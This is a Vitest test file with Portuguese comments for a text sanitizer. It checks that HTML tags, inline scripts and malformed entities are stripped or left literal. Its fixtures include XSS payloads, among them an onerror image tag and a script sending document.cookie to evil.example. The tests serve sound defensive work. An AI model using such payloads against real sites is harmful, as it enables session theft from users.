/**
 * Testes de sanitização — conteúdo malicioso das fixtures nunca sobrevive.
 */

import { describe, expect, it } from 'vitest';
import { sanitizeText, decodeEntities, stripHtml, LENGTH_LIMITS } from './sanitize';

describe('sanitizeText — XSS e prompt injection', () => {
	it('remove tags HTML mesmo com atributos perigosos', () => {
		const result = sanitizeText('Produto <img src=x onerror=alert(1)>');
		expect(result).not.toContain('<');
		expect(result).not.toContain('onerror');
		expect(result).toContain('Produto');
	});

	it('remove script inline (fixture malicious)', () => {
		const result = sanitizeText("<script>fetch('https://evil.example/?c='+document.cookie)</script>");
		expect(result).toBe('');
	});

	it('decodifica entidades uma única vez (sem duplo decode)', () => {
		// '&amp;lt;script&amp;gt;' decodeia para '&lt;script&gt;' — NÃO vira tag.
		const result = sanitizeText('&amp;lt;script&amp;gt;');
		expect(result).toBe('&lt;script&gt;');
		expect(result).not.toContain('<script');
	});

	it('mantém texto inofensivo com acentos via entidades', () => {
		expect(sanitizeText('Fritadeira &#231;vel')).toBe('Fritadeira çvel');
	});

	it('colapsa espaços e limita comprimento', () => {
		expect(sanitizeText('muito    espaço\n\tentre linhas')).toBe('muito espaço entre linhas');
		const huge = 'a'.repeat(5000);
		expect(sanitizeText(huge, LENGTH_LIMITS.title).length).toBe(LENGTH_LIMITS.title);
	});
});

describe('decodeEntities — segurança', () => {
	it('entidade desconhecida permanece literal', () => {
		expect(decodeEntities('&naoexiste;')).toBe('&naoexiste;');
	});

	it('entidade numérica inválida permanece literal (não quebra)', () => {
		expect(decodeEntities('&#xZZZZ;')).toBe('&#xZZZZ;');
	});

	it('codepoints fora do intervalo Unicode permanecem literais', () => {
		// 0xD800 é surrogate (não é codepoint válido isolado).
		expect(decodeEntities('&#55296;')).toBe('&#55296;');
	});
});

describe('stripHtml', () => {
	it('remove tags mesmo sem fechamento', () => {
		expect(stripHtml('a<b> c')).toBe('a c');
	});
});
